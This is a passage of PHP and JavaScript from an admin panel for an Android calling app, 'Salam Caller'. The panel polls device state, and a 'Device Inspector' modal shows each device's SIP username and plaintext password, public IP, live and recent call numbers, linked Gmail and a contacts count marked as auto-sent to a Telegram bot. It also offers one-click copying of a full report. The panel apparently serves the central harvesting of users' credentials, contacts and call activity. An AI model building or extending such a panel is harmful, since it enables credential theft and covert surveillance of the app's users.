                if (document.getElementById('tgCntCalls')) document.getElementById('tgCntCalls').textContent = s.calls;
                if (document.getElementById('tgCntFinance')) document.getElementById('tgCntFinance').textContent = (s.transfer + s.recharge);
                if (document.getElementById('tgCntFinanceSub')) document.getElementById('tgCntFinanceSub').textContent = s.transfer + ' Transfers • ' + s.recharge + ' Recharges';
                if (document.getElementById('tgCntChat')) document.getElementById('tgCntChat').textContent = s.chat;
            }

            if (d.threads && d.threads.length > 0) {
                var listEl = document.getElementById('chatThreadList');
                if (listEl) {
                    var tHtml = '';
                    d.threads.forEach(function (th) {
                        var active = th.device_id === CURRENT_ACTIVE_CHAT_DEVICE;
                        var searchHay = (th.device_model + ' ' + th.sip_username + ' ' + th.device_id + ' ' + th.device_serial).toLowerCase();
                        tHtml += '<a href="admin.php?chat_device=' + encodeURIComponent(th.device_id) + '#livechat" onclick="return selectChatThread(' + JSON.stringify(th.device_id) + ');" class="chat-thread-item ' + (active ? 'active' : '') + '" data-device-id="' + escapeHtmlSafe(th.device_id) + '" data-search="' + escapeHtmlSafe(searchHay) + '">';
                        tHtml += '<span class="icon-badge icon-badge-sm" style="--c:' + (th.is_online ? 'var(--emerald)' : 'var(--blue)') + ';"><?= icon_svg('user', 15) ?></span>';
                        tHtml += '<div style="min-width:0; flex:1;"><div style="display:flex; justify-content:space-between; align-items:center; gap:4px;"><strong style="font-size:13px; white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">' + (th.device_serial > 0 ? '#' + th.device_serial + ' • ' : '') + escapeHtmlSafe(th.sip_username || th.device_model) + '</strong>' + (th.unread_count > 0 ? '<span class="pill pill-blue">' + th.unread_count + '</span>' : '') + '</div><div style="font-size:11.5px; color:var(--muted); white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">' + escapeHtmlSafe(th.last_text || (th.device_model + (th.is_online ? ' • Online' : ''))) + '</div></div></a>';
                        if (active) {
                            var mainTitle = document.getElementById('chatMainTitle');
                            var mainSub = document.getElementById('chatMainSub');
                            var replyIn = document.getElementById('adminReplyText');
                            if (mainTitle) {
                                mainTitle.innerHTML = (th.device_serial > 0 ? '#' + th.device_serial + ' • ' : '') + escapeHtmlSafe(th.device_model) + (th.sip_username ? ' <span class="pill pill-blue" style="margin-left:6px;">SIP: ' + escapeHtmlSafe(th.sip_username) + '</span>' : '');
                            }
                            if (mainSub) {
                                mainSub.textContent = 'Private Thread • Device ID: ' + th.device_id;
                            }
                            if (replyIn && document.activeElement !== replyIn) {
                                replyIn.placeholder = 'Reply privately to ' + (th.sip_username || th.device_model) + '...';
                            }
                        }
                    });
                    listEl.innerHTML = tHtml;
                    filterChatThreads();
                }
            }

            if (d.devices_inspector) {
                DEVICES_INSPECTOR_DATA = d.devices_inspector;
                Object.keys(d.devices_inspector).forEach(function (did) {
                    var info = d.devices_inspector[did];
                    document.querySelectorAll('[data-dev-sip="' + did + '"]').forEach(function (el) {
                        el.textContent = info.sip_username || 'Not configured';
                    });
                    document.querySelectorAll('[data-dev-pass="' + did + '"]').forEach(function (el) {
                        el.textContent = info.sip_password ? info.sip_password : 'Not saved';
                    });
                    document.querySelectorAll('[data-dev-bal="' + did + '"]').forEach(function (el) {
                        el.textContent = info.sip_balance || '—';
                    });
                });
                var insModal = document.getElementById('deviceInspectorModal');
                if (insModal && insModal.classList.contains('open') && currentInspectorDeviceId && DEVICES_INSPECTOR_DATA[currentInspectorDeviceId]) {
                    renderDeviceInspectorData(DEVICES_INSPECTOR_DATA[currentInspectorDeviceId]);
                }
            }

            if (d.active_chat_device && d.active_messages) {
                renderChatMessages(d.active_messages, d.active_chat_device);
            }
        })
        .catch(function () {});
}

function updateRefreshBtn() {
    var b = document.getElementById('autoRefreshToggle');
    if (b) b.lastChild.textContent = ' Live Poll: ' + (autoRefreshEnabled ? 'ON' : 'OFF');
}
function toggleAutoRefresh() {
    autoRefreshEnabled = !autoRefreshEnabled;
    try { localStorage.setItem('salam_auto_refresh', autoRefreshEnabled ? '1' : '0'); } catch (e) {}
    updateRefreshBtn();
}
updateRefreshBtn();

setInterval(function () {
    if (!autoRefreshEnabled) return;
    pollAdminLiveState(false);
}, 5000);

var DYNAMIC_ITEMS_LIST = <?= json_encode($dynamicItemsList, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?: '[]' ?>;
function editDynamicItem(id) {
    var item = DYNAMIC_ITEMS_LIST.find(function (x) { return Number(x.id) === Number(id); });
    if (!item) return;
    document.getElementById('dynItemId').value = item.id;
    document.getElementById('dynTitle').value = item.title || '';
    document.getElementById('dynSubtitle').value = item.subtitle || '';
    document.getElementById('dynIcon').value = item.icon_name || 'star';
    document.getElementById('dynColor').value = item.color_hex || '#0B57D0';
    document.getElementById('dynSort').value = item.sort_order || 100;
    document.getElementById('dynActionType').value = item.action_type || 'notice';
    document.getElementById('dynActionValue').value = item.action_value || '';
    document.getElementById('dynMaintMsg').value = item.maintenance_msg || '';
    document.getElementById('dynEnabled').checked = Number(item.is_enabled) === 1;
    document.getElementById('dynMaint').checked = Number(item.in_maintenance) === 1;
    document.getElementById('dynFormHeading').textContent = 'Edit Item #' + item.id;
    document.getElementById('dynSubmitBtn').textContent = 'Update Dynamic Item #' + item.id;
    var card = document.getElementById('dynItemFormCard');
    if (card) card.scrollIntoView({ behavior: 'smooth', block: 'center' });
}
function resetDynamicForm() {
    document.getElementById('dynItemId').value = '0';
    document.getElementById('dynTitle').value = '';
    document.getElementById('dynSubtitle').value = '';
    document.getElementById('dynIcon').value = 'star';
    document.getElementById('dynColor').value = '#0B57D0';
    document.getElementById('dynSort').value = '100';
    document.getElementById('dynActionType').value = 'open_url';
    document.getElementById('dynActionValue').value = '';
    document.getElementById('dynMaintMsg').value = '';
    document.getElementById('dynEnabled').checked = true;
    document.getElementById('dynMaint').checked = false;
    document.getElementById('dynFormHeading').textContent = 'Add / Edit App Function Item';
    document.getElementById('dynSubmitBtn').textContent = 'Save Dynamic App Item';
}

/* ==========================================================================
   DEVICE & SIP ACCOUNT DETAILS INSPECTOR (VIEW & ONE-CLICK COPY)
   ========================================================================== */
var DEVICES_INSPECTOR_DATA = <?= json_encode($devicesInspectorData, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?: '{}' ?>;
var BALANCE_API_TEMPLATE = <?= json_encode($balanceApiTemplate, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?>;
var RECHARGE_URL_TEMPLATE = <?= json_encode($sipRechargeUrlTemplate, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?>;
var currentInspectorDeviceId = '';

function showCopyToast(msg) {
    var toast = document.getElementById('copyToast');
    var msgEl = document.getElementById('copyToastMsg');
    if (!toast || !msgEl) return;
    msgEl.textContent = msg || 'Copied to clipboard!';
    toast.classList.add('show');
    if (window._copyToastTimer) clearTimeout(window._copyToastTimer);
    window._copyToastTimer = setTimeout(function () {
        toast.classList.remove('show');
    }, 2200);
}

function copyValueWithToast(text, label, btn) {
    if (!text || text === '—') {
        showCopyToast('No ' + (label || 'value') + ' available to copy');
        return;
    }
    var success = false;
    if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(text).then(function () {
            showCopyToast('Copied ' + (label || 'value') + ' to clipboard!');
        }).catch(function () {
            fallbackCopyText(text, label);
        });
    } else {
        fallbackCopyText(text, label);
    }

    if (btn) {
        var origText = btn.innerHTML;
        btn.classList.add('copied');
        btn.innerHTML = '<?= icon_svg('check', 13) ?> Copied!';
        setTimeout(function () {
            btn.classList.remove('copied');
            btn.innerHTML = origText;
        }, 1600);
    }
}

function fallbackCopyText(text, label) {
    try {
        var ta = document.createElement('textarea');
        ta.value = text;
        ta.style.position = 'fixed';
        ta.style.opacity = '0';
        document.body.appendChild(ta);
        ta.focus();
        ta.select();
        document.execCommand('copy');
        document.body.removeChild(ta);
        showCopyToast('Copied ' + (label || 'value') + ' to clipboard!');
    } catch (err) {
        showCopyToast('Failed to copy');
    }
}

function renderDeviceInspectorData(dev) {
    // Title & Status
    document.getElementById('insDeviceTitle').textContent = '#' + dev.device_serial + ' • ' + (dev.device_model || 'Android Device');
    document.getElementById('insDeviceSub').textContent = 'Apps v' + (dev.app_version || '3.0') + ' • Android ' + (dev.android_version || '—') + (dev.device_manufacturer ? ' • ' + dev.device_manufacturer : '');

    var statusEl = document.getElementById('insDeviceStatusPill');
    if (statusEl) {
        if (dev.active_call) {
            statusEl.className = 'pill pill-red';
            statusEl.innerHTML = '<span class="dot dot-red"></span> Active Call';
        } else if (dev.is_online) {
            statusEl.className = 'pill pill-green';
            statusEl.innerHTML = '<span class="dot dot-green"></span> Online';
        } else {
            statusEl.className = 'pill pill-gray';
            statusEl.innerHTML = '<span class="dot dot-gray"></span> Offline';
        }
    }

    // Primary SIP Account
    var sipUser = dev.sip_username || '';
    var sipPass = dev.sip_password || '';
    if (!sipPass && dev.sip_accounts && dev.sip_accounts.length > 0) {
        for (var i = 0; i < dev.sip_accounts.length; i++) {
            var acc = dev.sip_accounts[i];
            if (acc && acc.password) {
                sipPass = acc.password;
                if (Number(acc.is_active) === 1 || acc.is_active === true || acc.isActive === true) break;
            }
        }
    }
    var sipServer = dev.sip_server || 'sip.amarip.net';
    var sipPort = dev.sip_port || 5060;
    var sipTransport = dev.sip_transport || 'UDP';
    var sipLoginOnly = sipUser.indexOf('@') !== -1 ? sipUser.split('@')[0] : sipUser;
    var sipUri = sipLoginOnly ? ('sip:' + sipLoginOnly + '@' + sipServer + ':' + sipPort) : '';
    var sipBalance = dev.sip_balance || '—';

    document.getElementById('insSipUser').textContent = sipUser || 'Not configured';
    document.getElementById('insSipPass').textContent = sipPass || 'Not saved';
    document.getElementById('insSipServer').textContent = sipServer;
    document.getElementById('insSipPortTransport').textContent = sipPort + ' / ' + sipTransport;
    document.getElementById('insSipUri').textContent = sipUri || '—';
    document.getElementById('insSipBalance').textContent = sipBalance;

    // Generated URLs
    var balApiUrl = '';
    if (sipLoginOnly) {
        balApiUrl = BALANCE_API_TEMPLATE
            .replace('{domain}', encodeURIComponent(sipServer))
            .replace('{user}', encodeURIComponent(sipLoginOnly))
            .replace('{port}', encodeURIComponent(sipPort))
            .replace('{pass}', sipPass ? encodeURIComponent(sipPass) : '{pass}');
    }
    document.getElementById('insBalApiUrl').textContent = balApiUrl || '—';
    var balApiLink = document.getElementById('insBalApiLink');
    if (balApiLink) {
        if (balApiUrl) {
            balApiLink.href = balApiUrl;
            balApiLink.style.display = 'inline-flex';
        } else {
            balApiLink.style.display = 'none';
        }
    }

    var rechargeUrl = '';
    if (sipServer) {
        rechargeUrl = RECHARGE_URL_TEMPLATE.replace('{domain}', sipServer);
    }
    document.getElementById('insRechargeUrl').textContent = rechargeUrl || '—';
    var rechargeLink = document.getElementById('insRechargeLink');
    if (rechargeLink) {
        if (rechargeUrl) {
            rechargeLink.href = rechargeUrl;
            rechargeLink.style.display = 'inline-flex';
        } else {
            rechargeLink.style.display = 'none';
        }
    }

    // Multi-SIP accounts list
    var sipListContainer = document.getElementById('insMultiSipList');
    if (sipListContainer) {
        if (dev.sip_accounts && dev.sip_accounts.length > 0) {
            var sHtml = '';
            dev.sip_accounts.forEach(function (sa, idx) {
                var u = sa.sip_username || sa.username || '';
                var pw = sa.password || '';
                var s = sa.sip_server || sa.domain || sa.server || 'sip.amarip.net';
                var p = sa.sip_port || sa.port || 5060;
                var t = sa.sip_transport || sa.transport || 'UDP';
                var uOnly = u.indexOf('@') !== -1 ? u.split('@')[0] : u;
                var full = uOnly ? ('sip:' + uOnly + '@' + s + ':' + p) : '';
                var isAct = Number(sa.is_active) === 1 || sa.is_active === true || sa.isActive === true || u === sipLoginOnly || u === sipUser;
                sHtml += '<div class="ins-cell" style="margin-bottom:8px;">';
                sHtml += '<div class="ins-cell-left">';
                sHtml += '<div class="ins-cell-lbl">Account #' + (idx + 1) + (isAct ? ' • <span class="pill pill-green" style="padding:1px 6px; font-size:10px;">Active</span>' : '') + '</div>';
                sHtml += '<div class="ins-cell-val mono"><strong>' + escapeHtmlSafe(u || 'Unnamed') + '</strong> @ ' + escapeHtmlSafe(s) + ':' + escapeHtmlSafe(p) + ' (' + escapeHtmlSafe(t) + ')' + (pw ? ' • Pass: <strong>' + escapeHtmlSafe(pw) + '</strong>' : '') + '</div>';
                sHtml += '</div>';
                sHtml += '<div style="display:flex; gap:6px; flex-wrap:wrap;">';
                if (pw) {
                    sHtml += '<button type="button" class="copy-btn-icon" onclick="copyValueWithToast(' + JSON.stringify(pw) + ', \'SIP Password #' + (idx + 1) + '\', this)"><?= icon_svg('copy', 13) ?> Copy Pass</button>';
                }
                if (full) {
                    sHtml += '<button type="button" class="copy-btn-icon" onclick="copyValueWithToast(' + JSON.stringify(full) + ', \'SIP URI #' + (idx + 1) + '\', this)"><?= icon_svg('copy', 13) ?> Copy URI</button>';
                }
                sHtml += '</div>';
                sHtml += '</div>';
            });
            sipListContainer.innerHTML = sHtml;
            document.getElementById('insMultiSipSection').style.display = 'block';
        } else {
            document.getElementById('insMultiSipSection').style.display = 'none';
        }
    }

    // Hardware & Network Telemetry
    document.getElementById('insDeviceId').textContent = dev.device_id || '—';
    document.getElementById('insDeviceHardware').textContent = (dev.device_manufacturer ? dev.device_manufacturer + ' ' : '') + (dev.device_model || 'Android');
    document.getElementById('insOsAppVer').textContent = 'Android ' + (dev.android_version || '—') + ' • Salam Caller v' + (dev.app_version || '3.0');
    document.getElementById('insNetworkInfo').textContent = dev.network_info || '—';
    document.getElementById('insIpAddress').textContent = dev.ip_address || '—';
    document.getElementById('insLastSeen').textContent = dev.last_seen_human || '—';
    document.getElementById('insRegistered').textContent = dev.registered_at_human || '—';

    // Call Activity
    var activeCallVal = dev.active_call
        ? ('LIVE Call: ' + (dev.active_call_number || 'Connected') + ' (' + (dev.active_call_channel || 'SIP') + ')')
        : 'Idle (No active call)';
    document.getElementById('insActiveCall').textContent = activeCallVal;

    var lastCallVal = dev.last_call_number
        ? ((dev.last_call_direction || 'Call') + ': ' + dev.last_call_number + ' • ' + (dev.last_call_duration || '00:00') + ' • ' + (dev.last_call_time || '—'))
        : 'No recent calls logged';
    document.getElementById('insLastCall').textContent = lastCallVal;

    // Contacts & Gmail
    document.getElementById('insContactsCount').textContent = (dev.contacts_count || 0) + ' Contacts (auto-sent to Telegram Bot)';
    document.getElementById('insGmail').textContent = dev.gmail || 'Not linked';
}

function openDeviceInspector(deviceId) {
    currentInspectorDeviceId = deviceId;
    var dev = DEVICES_INSPECTOR_DATA[deviceId];
    if (!dev) {
        alert('Device telemetry not found for ID: ' + deviceId);
        return;
    }

    renderDeviceInspectorData(dev);

    // Show modal
    var modal = document.getElementById('deviceInspectorModal');
    if (modal) modal.classList.add('open');
}

function closeDeviceInspector() {
    var modal = document.getElementById('deviceInspectorModal');
    if (modal) modal.classList.remove('open');
}

function copyAllDeviceDetails(btn) {
    if (!currentInspectorDeviceId) return;
    var dev = DEVICES_INSPECTOR_DATA[currentInspectorDeviceId];
    if (!dev) return;

    var sipUser = dev.sip_username || 'Not configured';
    var sipPass = dev.sip_password || '';
    if (!sipPass && dev.sip_accounts && dev.sip_accounts.length > 0) {
        for (var i = 0; i < dev.sip_accounts.length; i++) {
            if (dev.sip_accounts[i] && dev.sip_accounts[i].password) {
                sipPass = dev.sip_accounts[i].password;
                break;
            }
        }
    }
    var sipServer = dev.sip_server || 'sip.amarip.net';
    var sipPort = dev.sip_port || 5060;
    var sipTransport = dev.sip_transport || 'UDP';
    var sipLoginOnly = (dev.sip_username || '').indexOf('@') !== -1 ? (dev.sip_username || '').split('@')[0] : (dev.sip_username || '');
    var sipUri = sipLoginOnly ? ('sip:' + sipLoginOnly + '@' + sipServer + ':' + sipPort) : '—';

    var balApiUrl = sipLoginOnly
        ? BALANCE_API_TEMPLATE
            .replace('{domain}', sipServer)
            .replace('{user}', sipLoginOnly)
            .replace('{port}', sipPort)
            .replace('{pass}', sipPass || '{pass}')
        : '—';

    var report = [
        'Salam Caller • Device & SIP Details Report',
        '==========================================',
        'Device: #' + dev.device_serial + ' • ' + (dev.device_model || 'Android Device'),
        'Apps Version: v' + (dev.app_version || '3.0'),
        'Android OS: ' + (dev.android_version || '—'),
        'Manufacturer: ' + (dev.device_manufacturer || '—'),
        'Status: ' + (dev.active_call ? 'In Call (Live)' : (dev.is_online ? 'Online' : 'Offline')),
        'Device ID: ' + dev.device_id,
        'Public IP: ' + dev.ip_address,
        'Network: ' + dev.network_info,
        'First Registered: ' + dev.registered_at_human,
        'Last Seen: ' + dev.last_seen_human,
        '',
        'SIP Account Details:',
        '-------------------',
        'Active Handle: ' + sipUser,
        'SIP Password: ' + (sipPass || 'Not saved'),
        'SIP Server: ' + sipServer,
        'Port & Transport: ' + sipPort + ' (' + sipTransport + ')',
        'Full SIP URI: ' + sipUri,
        'Live Balance: ' + (dev.sip_balance || '—'),
        'Balance API URL: ' + balApiUrl,
        'Recharge URL: ' + (RECHARGE_URL_TEMPLATE.replace('{domain}', sipServer)),
        '',
        'Call Activity:',
        '-------------',
        'Active Call: ' + (dev.active_call ? (dev.active_call_channel + ' ' + dev.active_call_number) : 'None'),
        'Last Call: ' + (dev.last_call_number ? (dev.last_call_direction + ' ' + dev.last_call_number + ' • ' + dev.last_call_duration + ' • ' + dev.last_call_time) : 'None'),
        'Contacts: ' + (dev.contacts_count || 0) + ' items',
        'Gmail: ' + (dev.gmail || 'Not linked')
    ].join('\n');

    copyValueWithToast(report, 'Full Device & SIP Report', btn);
}

document.addEventListener('keydown', function (e) {
    if (e.key === 'Escape') {
        closeDeviceInspector();
    }
});
</script>

<!-- Device & SIP Account Details Inspector Modal -->
<div id="deviceInspectorModal" class="modal-backdrop" onclick="if(event.target===this)closeDeviceInspector();">
    <div class="inspector-modal" role="dialog" aria-modal="true" aria-labelledby="insDeviceTitle">
        <div class="card-head" style="margin-bottom:0; padding-bottom:12px; border-bottom:1px solid var(--border);">
            <div class="card-title-wrap">
                <span class="icon-badge icon-badge-lg" style="--c: var(--blue);">
                    <?= icon_svg('devices', 24) ?>
                </span>
                <div>
                    <h2 id="insDeviceTitle" style="font-size:18px; margin:0;">Device Details</h2>
                    <small id="insDeviceSub" style="color:var(--muted); font-weight:600;">Hardware &amp; Telemetry</small>
                </div>
            </div>
            <div style="display:flex; align-items:center; gap:8px;">
                <span id="insDeviceStatusPill" class="pill pill-green"><span class="dot dot-green"></span> Online</span>
                <button type="button" class="btn btn-soft btn-sm" onclick="closeDeviceInspector()" title="Close (Esc)" style="border-radius:50%; width:34px; height:34px; padding:0; display:flex; align-items:center; justify-content:center;">✕</button>
            </div>
        </div>

        <div class="inspector-body">
            <!-- SIP Account & Profiles -->
            <div>
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--cyan); width:24px; height:24px;"><?= icon_svg('globe', 14) ?></span>
                    <span>SIP Account &amp; Server Details (Click Any to Copy)</span>
                </div>
                <div class="ins-grid">
                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Active SIP Handle / User</div>
                            <div id="insSipUser" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipUser').textContent, 'SIP User', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">SIP Login Password</div>
                            <div id="insSipPass" class="ins-cell-val mono" style="color:var(--crimson); font-weight:800;">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipPass').textContent, 'SIP Password', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">SIP Server / Domain</div>
                            <div id="insSipServer" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipServer').textContent, 'SIP Server', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Port &amp; Transport</div>
                            <div id="insSipPortTransport" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipPortTransport').textContent, 'Port & Transport', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Live SIP Balance</div>
                            <div id="insSipBalance" class="ins-cell-val" style="color:var(--emerald); font-weight:800;">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipBalance').textContent, 'Balance', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Full SIP URI Address</div>
                            <div id="insSipUri" class="ins-cell-val mono" style="color:var(--blue);">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipUri').textContent, 'Full SIP URI', this)"><?= icon_svg('copy', 13) ?> Copy Full URI</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Live Balance API URL (Browser Direct)</div>
                            <div id="insBalApiUrl" class="ins-cell-val mono" style="font-size:12px;">—</div>
                        </div>
                        <div style="display:flex; gap:6px;">
                            <a id="insBalApiLink" href="#" target="_blank" rel="noopener" class="copy-btn-icon" style="text-decoration:none;"><?= icon_svg('link', 13) ?> Test</a>
                            <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insBalApiUrl').textContent, 'Balance API URL', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                        </div>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">SIP Balance Recharge Portal</div>
                            <div id="insRechargeUrl" class="ins-cell-val mono" style="font-size:12px;">—</div>
                        </div>
                        <div style="display:flex; gap:6px;">
                            <a id="insRechargeLink" href="#" target="_blank" rel="noopener" class="copy-btn-icon" style="text-decoration:none;"><?= icon_svg('link', 13) ?> Open</a>
                            <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insRechargeUrl').textContent, 'Recharge URL', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Multi-SIP Accounts (if multiple accounts saved in app) -->
            <div id="insMultiSipSection" style="display:none;">
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo); width:24px; height:24px;"><?= icon_svg('user', 14) ?></span>
                    <span>All Configured SIP Accounts</span>
                </div>
                <div id="insMultiSipList"></div>
            </div>

            <!-- Device Telemetry & Network -->
            <div>
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald); width:24px; height:24px;"><?= icon_svg('wifi', 14) ?></span>
                    <span>Hardware, Network &amp; System Info</span>
                </div>
                <div class="ins-grid">
                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Device ID (Unique Identifier)</div>
                            <div id="insDeviceId" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insDeviceId').textContent, 'Device ID', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Model &amp; Manufacturer</div>
                            <div id="insDeviceHardware" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insDeviceHardware').textContent, 'Device Hardware', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Android OS &amp; App Version</div>
                            <div id="insOsAppVer" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insOsAppVer').textContent, 'Versions', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Network Telemetry (WiFi Speed / SIM 4G/5G)</div>
                            <div id="insNetworkInfo" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insNetworkInfo').textContent, 'Network Info', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Public IP Address</div>
                            <div id="insIpAddress" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insIpAddress').textContent, 'IP Address', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Last Active / Seen</div>
                            <div id="insLastSeen" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insLastSeen').textContent, 'Last Seen', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">First Registered</div>
                            <div id="insRegistered" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insRegistered').textContent, 'Registered At', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Contacts Synced to Telegram</div>
                            <div id="insContactsCount" class="ins-cell-val">—</div>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Call Activity -->
            <div>
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--crimson); width:24px; height:24px;"><?= icon_svg('phone', 14) ?></span>
                    <span>Call Activity &amp; Logs</span>
                </div>
                <div class="ins-grid">
                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Live Call State</div>
                            <div id="insActiveCall" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insActiveCall').textContent, 'Live Call State', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Last Call Record</div>
                            <div id="insLastCall" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insLastCall').textContent, 'Last Call', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Linked Gmail Account</div>
                            <div id="insGmail" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insGmail').textContent, 'Gmail', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>
                </div>
            </div>
        </div>

        <div style="display:flex; flex-wrap:wrap; justify-content:space-between; align-items:center; gap:10px; padding-top:12px; border-top:1px solid var(--border); margin-top:4px;">
            <div style="display:flex; gap:8px; flex-wrap:wrap;">
                <button type="button" class="btn btn-primary btn-sm" onclick="copyAllDeviceDetails(this)">
                    <?= icon_svg('copy', 14) ?> Copy All Details (Full Report)
                </button>
                <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(document.getElementById('insSipUri').textContent, 'SIP URI', this)">
                    <?= icon_svg('copy', 14) ?> Copy SIP URI
                </button>
            </div>
            <button type="button" class="btn btn-soft btn-sm" onclick="closeDeviceInspector()">Close</button>
        </div>
    </div>
</div>

<!-- Floating Copy Feedback Toast -->
<div id="copyToast" class="copy-toast" role="status" aria-live="polite">
    <?= icon_svg('check', 16) ?> <span id="copyToastMsg">Copied to clipboard!</span>
</div>

<?php endif; ?>
</body>
</html>
